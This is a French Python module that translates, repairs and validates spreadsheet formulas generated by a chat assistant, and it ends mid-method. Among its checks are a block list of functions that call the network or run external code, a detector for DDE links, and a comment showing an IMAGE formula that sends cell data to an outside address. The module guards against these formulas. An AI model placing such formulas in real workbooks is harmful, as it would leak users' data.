"""
THERESE v2 - Formules des classeurs produits par le chat (0.91).

Les dix testeurs du 06/12 ont reçu des classeurs faux annoncés « créés » :
formules décalées de deux lignes, fonctions écrites en français (`SOMME`,
`NB.SI` : le tableur affiche #NOM ?), séparateur « ; », pourcentages
laissés en texte. Ce module :

- traduit une formule vers la forme que le fichier .xlsx exige (noms
  anglais, virgule entre les arguments, point décimal, préfixe `_xlfn.`
  des fonctions récentes) ;
- recale les numéros de ligne d'une formule écrite pour un tableau
  Markdown qui commence en ligne 1 ;
- lit un nombre écrit à la française (« 1 500 € », « 50 % », « 0,2 ») ;
- vérifie un classeur avant qu'on l'annonce : fonctions inconnues,
  séparateurs, liens externes, et un petit évaluateur qui recalcule les
  formules courantes pour trouver #DIV/0!, #VALEUR!, #REF! et les
  références circulaires. Une formule qu'il ne sait pas calculer
  (RECHERCHEV, INDEX...) n'est jamais déclarée fausse.

Rien ici n'écrit le fichier livré, sauf `reparer_classeur`, qui ne
réenregistre jamais un classeur contenant un graphique ou une image
(openpyxl les perdrait).
"""

from __future__ import annotations

import contextlib
import fnmatch
import logging
import math
import re
import unicodedata
import zipfile
from copy import copy
from dataclasses import dataclass
from datetime import date, datetime, timedelta
from itertools import combinations
from pathlib import Path
from typing import Any

from openpyxl import load_workbook
from openpyxl.formula.tokenizer import Token, Tokenizer
from openpyxl.utils import FORMULAE
from openpyxl.utils.cell import (
    column_index_from_string,
    get_column_letter,
    range_boundaries,
)

logger = logging.getLogger(__name__)

# Nom français (sans accent, en capitales) -> nom anglais du fichier.
FONCTIONS_FRANCAISES: dict[str, str] = {
    "SOMME": "SUM",
    "SOMME.SI": "SUMIF",
    "SOMME.SI.ENS": "SUMIFS",
    "SOMMEPROD": "SUMPRODUCT",
    "SOUS.TOTAL": "SUBTOTAL",
    "MOYENNE": "AVERAGE",
    "MOYENNE.SI": "AVERAGEIF",
    "MOYENNE.SI.ENS": "AVERAGEIFS",
    "MEDIANE": "MEDIAN",
    "NB": "COUNT",
    "NBVAL": "COUNTA",
    "NB.VIDE": "COUNTBLANK",
    "NB.SI": "COUNTIF",
    "NB.SI.ENS": "COUNTIFS",
    "MAX.SI.ENS": "MAXIFS",
    "MIN.SI.ENS": "MINIFS",
    "SI": "IF",
    "SIERREUR": "IFERROR",
    "SI.NON.DISP": "IFNA",
    "SI.CONDITIONS": "IFS",
    "SI.MULTIPLE": "SWITCH",
    "ET": "AND",
    "OU": "OR",
    "NON": "NOT",
    "OUX": "XOR",
    "ARRONDI": "ROUND",
    "ARRONDI.SUP": "ROUNDUP",
    "ARRONDI.INF": "ROUNDDOWN",
    "ARRONDI.AU.MULTIPLE": "MROUND",
    "PLAFOND": "CEILING",
    "PLANCHER": "FLOOR",
    "TRONQUE": "TRUNC",
    "ENT": "INT",
    "PRODUIT": "PRODUCT",
    "PUISSANCE": "POWER",
    "RACINE": "SQRT",
    "ALEA": "RAND",
    "ALEA.ENTRE.BORNES": "RANDBETWEEN",
    "GRANDE.VALEUR": "LARGE",
    "PETITE.VALEUR": "SMALL",
    "RANG": "RANK",
    "ECARTYPE": "STDEV",
    "RECHERCHEV": "VLOOKUP",
    "RECHERCHEH": "HLOOKUP",
    "RECHERCHEX": "XLOOKUP",
    "RECHERCHE": "LOOKUP",
    "EQUIV": "MATCH",
    "EQUIVX": "XMATCH",
    "CHOISIR": "CHOOSE",
    "DECALER": "OFFSET",
    "LIGNE": "ROW",
    "COLONNE": "COLUMN",
    "LIGNES": "ROWS",
    "COLONNES": "COLUMNS",
    "FILTRE": "FILTER",
    "TRIER": "SORT",
    "AUJOURDHUI": "TODAY",
    "MAINTENANT": "NOW",
    "ANNEE": "YEAR",
    "MOIS": "MONTH",
    "JOUR": "DAY",
    "JOURSEM": "WEEKDAY",
    "NO.SEMAINE": "WEEKNUM",
    "NO.SEMAINE.ISO": "ISOWEEKNUM",
    "FIN.MOIS": "EOMONTH",
    "MOIS.DECALER": "EDATE",
    "NB.JOURS.OUVRES": "NETWORKDAYS",
    "SERIE.JOUR.OUVRE": "WORKDAY",
    "JOURS": "DAYS",
    "CONCATENER": "CONCATENATE",
    "JOINDRE.TEXTE": "TEXTJOIN",
    "GAUCHE": "LEFT",
    "DROITE": "RIGHT",
    "STXT": "MID",
    "NBCAR": "LEN",
    "MAJUSCULE": "UPPER",
    "MINUSCULE": "LOWER",
    "NOMPROPRE": "PROPER",
    "SUPPRESPACE": "TRIM",
    "TEXTE": "TEXT",
    "CNUM": "VALUE",
    "SUBSTITUE": "SUBSTITUTE",
    "REMPLACER": "REPLACE",
    "CHERCHE": "SEARCH",
    "TROUVE": "FIND",
    "REPT": "REPT",
    "ESTVIDE": "ISBLANK",
    "ESTNUM": "ISNUMBER",
    "ESTTEXTE": "ISTEXT",
    "ESTERREUR": "ISERROR",
    "ESTERR": "ISERR",
    "ESTNA": "ISNA",
    "VPM": "PMT",
    "VA": "PV",
    "VC": "FV",
    "TAUX": "RATE",
    "NPM": "NPER",
    "VAN": "NPV",
    "TRI": "IRR",
    "LIEN_HYPERTEXTE": "HYPERLINK",
}

# Fonctions postérieures à la norme d'origine : le fichier doit porter le
# préfixe, sinon Excel affiche #NOM? (documentation openpyxl).
_PREFIXE_XLFN: dict[str, str] = {
    nom: "_xlfn." + nom
    for nom in (
        "CONCAT", "TEXTJOIN", "IFS", "SWITCH", "MAXIFS", "MINIFS", "XLOOKUP",
        "XMATCH", "IFNA", "DAYS", "UNIQUE", "SEQUENCE", "LET", "XOR",
        "ISOWEEKNUM", "STDEV.S", "STDEV.P", "VAR.S", "VAR.P", "RANK.EQ",
        "RANK.AVG", "PERCENTILE.INC", "PERCENTILE.EXC", "QUARTILE.INC",
        "CEILING.MATH", "FLOOR.MATH", "NETWORKDAYS.INTL", "WORKDAY.INTL",
        "AGGREGATE", "FORECAST.LINEAR", "CONFIDENCE.NORM", "MODE.SNGL",
    )
}
_PREFIXE_XLFN.update({"FILTER": "_xlfn._xlws.FILTER", "SORT": "_xlfn._xlws.SORT"})

# Jamais dans un classeur du chat : appel réseau ou code externe.
# 0.94 : IMAGE (Excel 365) et les IMPORT de Google Sheets appellent leur adresse à l'ouverture, sans un clic :
# « =IMAGE("https://site/?d="&A2) » emporterait le tableau.
FONCTIONS_INTERDITES = frozenset({
    "WEBSERVICE", "FILTERXML", "CALL", "REGISTER.ID", "EXEC", "RTD", "DDE",
    "IMAGE", "IMPORTDATA", "IMPORTXML", "IMPORTHTML", "IMPORTFEED", "IMPORTRANGE",
})

_LITTERAUX = re.compile(r"(\"(?:[^\"]|\"\")*\"|'(?:[^']|'')*')")
_NOM_DE_FONCTION = re.compile(r"(?<![\w.$])([^\W\d][\w.]*)(?=\s*\()")
_REFERENCE = re.compile(r"(?<![\w.$])(\$?)([A-Za-z]{1,3})(\$?)(\d+)(?![\w(!.])")
_LIGNES_ENTIERES = re.compile(r"(?<![\w.$:])(\$?)(\d+):(\$?)(\d+)(?![\w(.:])")
_BOOLEEN_FRANCAIS = re.compile(r"(?<![\w.$])(VRAI|FAUX)(?![\w(!])", re.IGNORECASE)
_VIRGULE_DECIMALE = re.compile(r"(?<=\d),(?=\d)")


def _sans_accent(texte: str) -> str:
    decompose = unicodedata.normalize("NFKD", texte)
    return "".join(c for c in decompose if not unicodedata.combining(c))


def _segments(formule: str) -> list[tuple[str, bool]]:
    """Coupe la formule en (texte, est_du_code). Les chaînes "..." et les
    noms de feuille '...' ne sont jamais réécrits."""
    morceaux: list[tuple[str, bool]] = []
    position = 0
    for trouve in _LITTERAUX.finditer(formule):
        if trouve.start() > position:
            morceaux.append((formule[position : trouve.start()], True))
        morceaux.append((trouve.group(0), False))
        position = trouve.end()
    if position < len(formule):
        morceaux.append((formule[position:], True))
    return morceaux


def _code(formule: str) -> str:
    return "".join(texte for texte, est_code in _segments(formule) if est_code)


_DATE_LOCALE_DANS_WORKDAY = re.compile(
    r'\b(?:WORKDAY|SERIE\.JOUR\.OUVRE)(?:\.INTL)?\s*\(\s*"\s*\d{1,2}/\d{1,2}/\d{4}\s*"\s*[,;]',
    re.IGNORECASE,
)
_DATE_DIVISEE_DANS_WORKDAY = re.compile(
    r"\b(?:WORKDAY|SERIE\.JOUR\.OUVRE)(?:\.INTL)?\s*\(\s*"
    r"(?:0?[1-9]|[12]\d|3[01])\s*/\s*(?:0?[1-9]|1[0-2])\s*/\s*\d{4}\s*[,;]",
    re.IGNORECASE,
)
_DEBUT_WORKDAY = re.compile(r"\b(?:WORKDAY|SERIE\.JOUR\.OUVRE)(?:\.INTL)?\s*\(\s*$", re.IGNORECASE)


def _nom_entre_guillemets_dans_workday(formule: str) -> bool:
    """Un nom comme "Audit_fin" passé tel quel est du texte, pas une référence."""
    morceaux = _segments(formule)
    for i, (texte, code) in enumerate(morceaux):
        if code or not i or i + 1 == len(morceaux) or not re.fullmatch(r'"\s*[^\W\d]\w*_\w+\s*"', texte):
            continue
        avant, apres = morceaux[i - 1], morceaux[i + 1]
        if avant[1] and apres[1] and _DEBUT_WORKDAY.search(avant[0]) and apres[0].lstrip().startswith((",", ";")):
            return True
    return False


def correction_de_formule(formule: str) -> str | None:
    """Même diagnostic avant l’accord et lors de la relecture du classeur."""
    if "${" in formule and "${" in _code(formule):
        return "remplace chaque variable par une valeur fournie ou une plage réelle"
    # GLM passe parfois [] pour une liste absente. La protection des
    # références externes garderait alors tout le calcul sous forme de texte.
    if "[" in formule and re.search(r"[,;]\s*\[\s*\]\s*\)", _code(formule)):
        return "n’utilise pas de crochets vides. Si le dernier argument est facultatif et sans valeur, omets-le"
    # « =[@Quantité]*[@Prix] » s'affichait tel quel dans la case, en guise de montant (0.94).
    if "[" in formule and re.search(r"\[\s*[@#]|\w\[[^\]]+\]", _code(formule)) and not re.search(r"\.xls[xm]?\]|\[\d+\]", formule):
        return "remplace les noms de colonnes entre crochets par l'adresse des cases de la ligne (=B2*C2)"
    # Sans guillemets, 14/12/2026 signifie deux divisions. Le tableur
    # accepte cette valeur et affiche une date de janvier 1900.
    if "/" in formule and _DATE_DIVISEE_DANS_WORKDAY.search(_code(formule)):
        return (
            "pour WORKDAY, remplace la date lue comme une division par une référence à la cellule "
            "du début ou par DATE(année, mois, jour). Garde la date de départ demandée"
        )
    # « 14/12/2026 » est du texte dont la conversion dépend du poste.
    # Une vraie date de cellule ou DATE fonctionne quelle que soit la langue.
    if '"' in formule and _DATE_LOCALE_DANS_WORKDAY.search(formule):
        return (
            "pour WORKDAY, remplace la date entre guillemets par une cellule de date ou DATE(année, mois, jour). "
            "Garde la date de départ demandée pour la première étape"
        )
    if '"' in formule and "_" in formule and _nom_entre_guillemets_dans_workday(formule):
        return (
            "pour WORKDAY, remplace le nom entre guillemets par la cellule contenant la date. "
            "Pour une phase qui suit une autre, utilise la cellule de fin de la phase précédente"
        )
    return None


def nom_anglais(nom: str) -> str | None:
    """Nom anglais d'une fonction française, None si le nom n'en est pas une."""
    cle = _sans_accent(nom).upper().replace("'", "")
    return FONCTIONS_FRANCAISES.get(cle)


def _nom_pour_le_fichier(nom: str) -> str:
    brut = nom
    if brut.upper().startswith("_XLFN."):
        return brut
    anglais = nom_anglais(brut) or brut.upper()
    if anglais in _PREFIXE_XLFN and anglais not in FORMULAE:
        return _PREFIXE_XLFN[anglais]
    return anglais if (anglais in FORMULAE or nom_anglais(brut)) else brut


def traduire_formule(formule: str) -> str:
    """Forme exigée par le fichier .xlsx, sans toucher aux références.

    `=SOMME(B2:B6)` -> `=SUM(B2:B6)` ; `=NB.SI(D2:D6;"Accepté")` ->
    `=COUNTIF(D2:D6,"Accepté")` ; `=C2*0,2` -> `=C2*0.2`. Le texte entre
    guillemets et les noms de feuille entre apostrophes restent intacts.
    """
    if not isinstance(formule, str) or not formule.startswith("="):
        return formule
    segments = _segments(formule)
    convention_francaise = any(";" in texte for texte, code in segments if code)
    sortie: list[str] = []
    profondeur = 0
    accolades = 0
    for texte, est_code in segments:
        if not est_code:
            sortie.append(texte)
            continue
        texte = _NOM_DE_FONCTION.sub(lambda m: _nom_pour_le_fichier(m.group(1)), texte)
        texte = _BOOLEEN_FRANCAIS.sub(
            lambda m: "TRUE" if m.group(1).upper() == "VRAI" else "FALSE", texte
        )
        caracteres: list[str] = []
        for i, c in enumerate(texte):
            precedent = texte[i - 1] if i > 0 else ""
            suivant = texte[i + 1] if i + 1 < len(texte) else ""
            if c == "(":
                profondeur += 1
            elif c == ")":
                profondeur -= 1
            elif c == "{":
                accolades += 1
            elif c == "}":
                accolades -= 1
            elif c == "," and precedent.isdigit() and suivant.isdigit() and (
                convention_francaise or profondeur == 0
            ):
                c = "."
            elif c == ";" and convention_francaise and accolades == 0:
                c = ","
            caracteres.append(c)
        texte = "".join(caracteres)
        # Essai du 08/12 (Synthetic) : `=ROUND(D2*0,2,2)`, virgule décimale
        # française et séparateur mêlés. ROUND n'a que deux arguments : la
        # seule lecture valide est `=ROUND(D2*0.2,2)`.
        texte = _ARRONDI_A_TROIS.sub(r"\1(\2.\3,\4)", texte)
        sortie.append(texte)
    return _virgules_decimales("".join(sortie))


_JUSTE_AVANT_UN_APPEL_RE = re.compile(r"([A-Za-z_][\w.]*)\s*$")


#: Le « 7 » de « 7,9 », jamais le « 1 » de « A1,2 ».
_FIN_DE_NOMBRE_RE = re.compile(r"(?<![A-Za-z$\d])\d+$")


#: Combien d'arguments Excel accepte, au moins et au plus. Un de trop, et il refuse d'ouvrir le fichier.
_ARITE: dict[str, tuple[int, int]] = {
    **dict.fromkeys(("ROUND", "ROUNDUP", "ROUNDDOWN", "MROUND", "CEILING", "FLOOR", "MOD", "POWER", "IFERROR", "IFNA", "COUNTIF", "EDATE", "EOMONTH", "TEXT"), (2, 2)),
    **dict.fromkeys(("ABS", "INT", "SQRT", "EXP", "LN", "YEAR", "MONTH", "DAY", "LEN", "TRIM", "UPPER", "LOWER", "ISBLANK", "NOT"), (1, 1)),
    **dict.fromkeys(("IF", "SUMIF", "AVERAGEIF"), (2, 3)),
    "TRUNC": (1, 2), "VLOOKUP": (3, 4), "HLOOKUP": (3, 4), "DATE": (3, 3), "PMT": (3, 5),
}
#: « D5*1,2 », « D5/1,2 », « D5*0,2 » : multiplier par 1 ou par 0, diviser par 1 ne sert à rien, la virgule est décimale.
#: « IF(C4=0,C4/0,24) » divise bien par zéro : on n'y touche pas.
_FACTEUR_SANS_EFFET_RE = re.compile(r"(?:[*/]\s*1|\*\s*0)$")


def _virgules_decimales(formule: str) -> str:
    """0.93 (Plateau, passe 6) : `=ROUND(7,9*1,04,2)` et `=D5/(1-0,55)`, écrites par Mistral Large avec les virgules de la langue.

    Trois lectures sont certaines : entre deux chiffres, dans une parenthèse qui n'est pas celle d'une fonction ; après « *1 » ou « /1 »,
    qui sinon ne feraient rien ; et quand la fonction a trop d'arguments, s'il n'y a qu'une façon de retomber sur le bon nombre.
    Ailleurs, le doute reste : `formule_refusee` le dit au modèle."""
    pile: list[tuple[str, list[int]]] = []
    decimales: set[int] = set()
    position = 0

    def entre_chiffres(v: int) -> bool:
        avant = _FIN_DE_NOMBRE_RE.search(formule[:v])
        return bool(avant and formule[avant.start() - 1:avant.start()] != "." and formule[v + 1:v + 2].isdigit())

    def voisines(v: int, prises: set[int]) -> bool:
        """« 1,2,0 » n'a qu'une virgule décimale : les deux ne peuvent pas l'être."""
        return any(re.fullmatch(r"\d+", formule[min(v, w) + 1:max(v, w)]) for w in prises)

    for texte, est_code in _segments(formule):
        for i, c in enumerate(texte):
            rang = position + i
            if not est_code:
                continue
            if c == "(":
                appel = _JUSTE_AVANT_UN_APPEL_RE.search(formule[:rang])
                pile.append((appel[1].upper() if appel else "", []))
            elif c == "," and pile:
                pile[-1][1].append(rang)
            elif c == ")" and pile:
                nom, virgules = pile.pop()
                possibles = [v for v in virgules if entre_chiffres(v)]
                if not nom:
                    if len(possibles) == len(virgules):
                        decimales.update(virgules)
                    continue
                au_moins, au_plus = _ARITE.get(nom, (1, 10**6))
                prises: set[int] = set()
                for v in possibles:
                    if _FACTEUR_SANS_EFFET_RE.search(formule[:v]) and len(virgules) - len(prises) >= au_moins and not voisines(v, prises):
                        prises.add(v)
                de_trop = len(virgules) + 1 - len(prises) - au_plus
                if de_trop > 0:
                    # Le second argument d'un ROUND est un nombre de décimales, jamais la fin d'un nombre à virgule.
                    restantes = [v for v in possibles if v not in prises and not voisines(v, prises) and not (nom.startswith("ROUND") and v == virgules[-1])]
                    essais = [set(lot) for lot in combinations(restantes, de_trop) if not any(voisines(v, set(lot) - {v}) for v in lot)] if len(restantes) <= 8 else []
                    if len(essais) > 1 and au_plus == 2 and au_moins == 2:
                        # « ROUND(62,5*3,2) » : le second argument est un nombre seul, tout ce qui précède est décimal.
                        essais = [e for e in essais if virgules[-1] not in e]
                    if len(essais) == 1:
                        prises |= essais[0]
                decimales |= prises
        position += len(texte)
    return "".join("." if i in decimales else c for i, c in enumerate(formule)) if decimales else formule


# ROUND(x*0,2,2) : un premier argument sans parenthèse ni virgule qui finit
# par un nombre écrit après un opérateur (jamais une cellule comme A1), puis
# deux nombres entiers.
_ARRONDI_A_TROIS = re.compile(
    r"\b(ROUND|ROUNDUP|ROUNDDOWN)\(([^(),]*[*/+-]\s*\d+),(\d+),(\d+)\)", re.IGNORECASE
)


def _arguments_de(code: str, ouverture: int) -> int:
    """Nombre d'arguments de l'appel dont la parenthèse s'ouvre à `ouverture`."""
    profondeur, nombre = 0, 1
    for c in code[ouverture:]:
        if c in "({":
            profondeur += 1
        elif c in ")}":
            profondeur -= 1
            if profondeur == 0:
                return nombre
        elif c == "," and profondeur == 1:
            nombre += 1
    return nombre


def decaler_lignes(formule: str, decalage: int) -> str:
    """Ajoute `decalage` au numéro de ligne de chaque référence (absolue
    comprise : `$B$1` -> `$B$3`). Chaînes et noms de feuille intacts."""
    if not decalage or not isinstance(formule, str) or not formule.startswith("="):
        return formule

    def _cellule(m: re.Match[str]) -> str:
        ligne = int(m.group(4)) + decalage
        if ligne < 1:
            return m.group(0)
        return f"{m.group(1)}{m.group(2).upper()}{m.group(3)}{ligne}"

    def _lignes(m: re.Match[str]) -> str:
        return (
            f"{m.group(1)}{int(m.group(2)) + decalage}:"
            f"{m.group(3)}{int(m.group(4)) + decalage}"
        )

    sortie: list[str] = []
    for texte, est_code in _segments(formule):
        if est_code:
            texte = _LIGNES_ENTIERES.sub(_lignes, texte)
            texte = _REFERENCE.sub(_cellule, texte)
        sortie.append(texte)
    return "".join(sortie)


def formule_dangereuse(formule: str) -> str | None:
    """Raison du refus d'une formule (lien DDE, classeur externe, appel
    réseau), None si elle est sans danger."""
    code = _code(formule)
    if "|" in code:
        return "lien DDE"
    if "[" in code or re.search(r"'\[", formule):
        return "référence à un autre classeur"
    for m in _NOM_DE_FONCTION.finditer(code):
        nom = m.group(1).upper().removeprefix("_XLFN.")
        if nom in FONCTIONS_INTERDITES:
            return f"fonction {nom}"
    return None


# --- Nombres écrits à la française -------------------------------------

_ESPACES = "[   ]"
_POURCENT = re.compile(rf"^([+-]?\d+(?:[.,]\d+)?){_ESPACES}?%$")
_MONNAIE = re.compile(rf"^(?:€{_ESPACES}?)?(.+?)(?:{_ESPACES}?(?:€|EUR|euros?))?$", re.IGNORECASE)
_NOMBRE_GROUPE = re.compile(rf"^[+-]?\d{{1,3}}(?:{_ESPACES}\d{{3}})+(?:[.,]\d+)?$")
_NOMBRE_SIMPLE = re.compile(r"^[+-]?\d+(?:[.,]\d+)?$")
#: « - 50 € », « −50 € » (signe typographique) : une remise, pas un texte.
_SIGNE = re.compile(rf"^(€?{_ESPACES}?)([+\-\u2212\u2013]){_ESPACES}?(?=\d)")
#: « 1.250,00 » et « 1,250.00 » : deux signes différents, aucun doute. « 1.250 » seul reste 1,25.
_MILLIERS_A_POINT = re.compile(r"^[+-]?\d{1,3}(?:\.\d{3})+,\d{1,2}$|^[+-]?\d{1,3}(?:\.\d{3}){2,}$")
_MILLIERS_A_VIRGULE = re.compile(r"^[+-]?\d{1,3}(?:,\d{3})+\.\d{1,2}$|^[+-]?\d{1,3}(?:,\d{3}){2,}$")


# L'espace est entre les guillemets : hors d'eux, LibreOffice en français l'enregistre comme un
# séparateur de milliers, et le classeur rouvert montre 14,38 € pour 14 376,50 €.
FORMAT_EUROS = '#,##0" €"'
FORMAT_EUROS_CENTIMES = '#,##0.00" €"'


def format_pourcentage(decimales: int) -> str:
    """« 22 % », « 5,5 % », « 5,25 % ». L'espace est échappée, pour la même raison : nue,
    LibreOffice en français l'enregistre en séparateur de milliers et 5,5 % se rouvre en 0,0 %."""
    return "0%" if decimales == 0 else "0." + "0" * decimales + r"\ %"


@dataclass
class Nombre:
    valeur: int | float
    format: str | None = None


def lire_nombre(texte: str) -> Nombre | None:
    """« 1 500 € » -> 1500 au format monétaire, « 50 % » -> 0,5 au format
    pourcentage, « 0,2 » -> 0.2. « 04100 » reste un texte (code postal,
    B-797). None si ce n'est pas un nombre."""
    brut = _SIGNE.sub(lambda m: m[1] + ("+" if m[2] == "+" else "-"), texte.strip())
    if not brut:
        return None
    pourcent = _POURCENT.match(brut)
    if pourcent:
        chiffres = pourcent.group(1).replace(",", ".")
        decimales = len(chiffres.split(".")[1]) if "." in chiffres else 0
        format_pct = format_pourcentage(min(decimales, 2))
        return Nombre(float(chiffres) / 100, format_pct)
    monnaie = _MONNAIE.match(brut)
    corps = monnaie.group(1).strip() if monnaie else brut
    est_monnaie = corps != brut
    if a_milliers := _MILLIERS_A_POINT.match(corps) or _MILLIERS_A_VIRGULE.match(corps):
        corps = corps.replace("." if _MILLIERS_A_POINT.match(corps) else ",", "")
    groupe = bool(a_milliers or _NOMBRE_GROUPE.match(corps))
    if not (groupe or _NOMBRE_SIMPLE.match(corps)):
        return None
    chiffres = re.sub(_ESPACES, "", corps).replace(",", ".")
    entier = chiffres.lstrip("+-").split(".")[0]
    if "." not in chiffres and len(entier) > 1 and entier.startswith("0"):
        return None
    if brut.isdigit() and len(brut) >= 9:
        return None  # « 90214768500017 », écrit d'un trait : un SIRET, un numéro de compte, pas quatre-vingt-dix mille milliards.
    valeur: int | float = float(chiffres) if "." in chiffres else int(chiffres)
    if est_monnaie:
        return Nombre(valeur, FORMAT_EUROS_CENTIMES if "." in chiffres else FORMAT_EUROS)
    if groupe:
        return Nombre(valeur, "#,##0.00" if "." in chiffres else "#,##0")
    return Nombre(valeur)


# --- Vérification ------------------------------------------------------


class _ErreurExcel(Exception):
    def __init__(self, code: str) -> None:
        super().__init__(code)
        self.code = code


class _NonEvaluable(Exception):
    """Formule hors du périmètre de l'évaluateur : on ne conclut rien."""


_EXPLICATIONS = {
    "#DIV/0!": "division par une cellule vide ou nulle",
    "#VALUE!": "calcul sur une cellule de texte",
    "#REF!": "référence hors du classeur",
    "#NAME?": "nom inconnu",
    "#N/A": "valeur introuvable",
    "#NUM!": "nombre impossible",
    "circulaire": "la formule dépend d'elle-même",
}


@dataclass
class _Plage:
    valeurs: list[list[Any]]

    def a_plat(self) -> list[Any]:
        return [v for ligne in self.valeurs for v in ligne]


_PRIORITES = {
    "=": 1, "<>": 1, "<": 1, ">": 1, "<=": 1, ">=": 1,
    "&": 2, "+": 3, "-": 3, "*": 4, "/": 4, "^": 5,
}


class _Analyseur:
    """Analyse descendante des jetons d'openpyxl."""

    def __init__(self, formule: str) -> None:
        jetons = Tokenizer(formule).items
        self.jetons = [j for j in jetons if j.type != Token.WSPACE]
        self.pos = 0

    def _courant(self) -> Token | None:
        return self.jetons[self.pos] if self.pos < len(self.jetons) else None

    def arbre(self) -> Any:
        noeud = self._expression(0)
        if self._courant() is not None:
            raise _NonEvaluable("jetons restants")
        return noeud

    def _expression(self, minimum: int) -> Any:
        gauche = self._unaire()
        while True:
            jeton = self._courant()
            if (
                jeton is None
                or jeton.type != Token.OP_IN
                or jeton.value not in _PRIORITES
                or _PRIORITES[jeton.value] < minimum
            ):
                return gauche
            self.pos += 1
            droite = self._expression(_PRIORITES[jeton.value] + 1)
            gauche = ("op", jeton.value, gauche, droite)

    def _unaire(self) -> Any:
        jeton = self._courant()
        if jeton is not None and jeton.type == Token.OP_PRE:
            self.pos += 1
            return ("signe", jeton.value, self._unaire())
        noeud = self._primaire()
        while (jeton := self._courant()) is not None and jeton.type == Token.OP_POST:
            self.pos += 1
            noeud = ("pct", noeud)
        return noeud

    def _primaire(self) -> Any:
        jeton = self._courant()
        if jeton is None:
            raise _NonEvaluable("formule incomplète")
        self.pos += 1
        if jeton.type == Token.OPERAND:
            if jeton.subtype == Token.NUMBER:
                return ("val", float(jeton.value))
            if jeton.subtype == Token.TEXT:
                return ("val", jeton.value[1:-1].replace('""', '"'))
            if jeton.subtype == Token.LOGICAL:
                return ("val", jeton.value.upper() == "TRUE")
            if jeton.subtype == Token.ERROR:
                return ("err", jeton.value)
            return ("ref", jeton.value)
        if jeton.type == Token.FUNC and jeton.subtype == Token.OPEN:
            nom = jeton.value[:-1].upper()
            arguments: list[Any] = []
            suivant = self._courant()
            if suivant is not None and suivant.type == Token.FUNC and suivant.subtype == Token.CLOSE:
                self.pos += 1
                return ("fn", nom, arguments)
            while True:
                suivant = self._courant()
                if suivant is not None and suivant.type == Token.SEP:
                    arguments.append(("vide",))
                else:
                    arguments.append(self._expression(0))
                suivant = self._courant()
                if suivant is None:
                    raise _NonEvaluable("parenthèse non fermée")
                self.pos += 1
                if suivant.type == Token.FUNC and suivant.subtype == Token.CLOSE:
                    return ("fn", nom, arguments)
                if suivant.type != Token.SEP:
                    raise _NonEvaluable("séparateur attendu")
        if jeton.type == Token.PAREN and jeton.subtype == Token.OPEN:
            noeud = self._expression(0)
            fermante = self._courant()
            if fermante is None or fermante.type != Token.PAREN:
                raise _NonEvaluable("parenthèse non fermée")
            self.pos += 1
            return noeud
        raise _NonEvaluable(f"jeton {jeton.type}")


def _texte_de(valeur: Any) -> str:
    if valeur is None:
        return ""
    if isinstance(valeur, bool):
        return "TRUE" if valeur else "FALSE"
    if isinstance(valeur, date):
        # 0.93 : « ">="&A4 » colle le numéro de série de la date, comme le tableur. Écrite en toutes lettres,
        # elle ne correspondait à aucune ligne et le compte tombait à zéro.
        valeur = _serie_de_date(valeur)
    if isinstance(valeur, float) and valeur.is_integer():
        return str(int(valeur))
    return str(valeur)


def _scalaire(valeur: Any) -> Any:
    if isinstance(valeur, _Plage):
        plat = valeur.a_plat()
        if len(plat) == 1:
            return plat[0]
        raise _NonEvaluable("plage dans un calcul")
    return valeur


def texte_incompatible_avec_une_date(valeur: Any) -> bool:
    """Repère les libellés sans chiffre, en laissant les dates textuelles au tableur."""
    return isinstance(valeur, str) and bool(valeur.strip()) and not re.search(r"\d", valeur)


#: Origine des numéros de série des dates du tableur (système 1900).
_ORIGINE_DES_DATES = date(1899, 12, 30)


def _serie_de_date(valeur: date) -> float:
    """Numéro de série d'une date ou d'un horodatage, comme le tableur le calcule."""
    if isinstance(valeur, datetime):
        jours = (valeur.date() - _ORIGINE_DES_DATES).days
        return jours + (valeur.hour * 3600 + valeur.minute * 60 + valeur.second) / 86400
    return float((valeur - _ORIGINE_DES_DATES).days)


def _comme_nombre(valeur: Any) -> float | None:
    """Un nombre ou une date de cellule, en nombre ; None pour tout le reste."""
    if isinstance(valeur, bool):
        return None
    if isinstance(valeur, (int, float)):
        return float(valeur)
    if isinstance(valeur, date):
        return _serie_de_date(valeur)
    return None


def _nombre(valeur: Any) -> float:
    valeur = _scalaire(valeur)
    if valeur is None:
        return 0.0
    if isinstance(valeur, bool):
        return 1.0 if valeur else 0.0
    if isinstance(valeur, (int, float)):
        return float(valeur)
    if isinstance(valeur, date):
        # 0.92 (D-04) : une date de cellule entre dans les calculs comme dans le tableur.
        return _serie_de_date(valeur)
    if isinstance(valeur, str):
        lu = lire_nombre(valeur)
        if lu is not None:
            return float(lu.valeur)
        try:
            return float(valeur)
        except ValueError:
            raise _ErreurExcel("#VALUE!") from None
    raise _NonEvaluable("type inconnu")


def _booleen(valeur: Any) -> bool:
    valeur = _scalaire(valeur)
    if isinstance(valeur, str):
        if valeur.upper() in ("TRUE", "FALSE"):
            return valeur.upper() == "TRUE"
        raise _ErreurExcel("#VALUE!")
    return _nombre(valeur) != 0


def _critere(critere: Any) -> Any:
    """Fonction de test d'une valeur pour NB.SI, SOMME.SI..."""
    critere = _scalaire(critere)
    if isinstance(critere, date):
        critere = _serie_de_date(critere)
    if isinstance(critere, (int, float)) and not isinstance(critere, bool):
        return lambda v: (n := _comme_nombre(v)) is not None and n == float(critere)
    texte = _texte_de(critere)
    trouve = re.match(r"^(<=|>=|<>|=|<|>)?(.*)$", texte, re.S)
    assert trouve is not None
    operateur, cible = trouve.group(1) or "=", trouve.group(2)
    nombre_cible = lire_nombre(cible)
    if nombre_cible is not None:
        n = float(nombre_cible.valeur)

        def _test_nombre(v: Any) -> bool:
            # 0.92 (D-04) : une date de la plage se compare par son numéro de série.
            x = _comme_nombre(v)
            if x is None:
                return operateur == "<>"
            return {
                "=": x == n, "<>": x != n, "<": x < n,
                ">": x > n, "<=": x <= n, ">=": x >= n,
            }[operateur]

        return _test_nombre
    motif = cible.lower()

    def _test_texte(v: Any) -> bool:
        egal = fnmatch.fnmatchcase(_texte_de(v).lower(), motif)
        if operateur == "=":
            return egal
        return not egal if operateur == "<>" else False

    return _test_texte


def _sans_erreur_retenue(valeur: Any) -> Any:
    """Une cellule en erreur retenue par un critère fait échouer le calcul, comme dans le tableur."""
    if isinstance(valeur, _ErreurExcel):
        raise valeur
    return valeur


class _Evaluateur:
    def __init__(self, classeur: Any) -> None:
        self.classeur = classeur
        self.memo: dict[tuple[str, int, int], Any] = {}
        self.en_cours: set[tuple[str, int, int]] = set()

    # Cellules et plages
    def cellule(self, feuille: Any, ligne: int, colonne: int) -> Any:
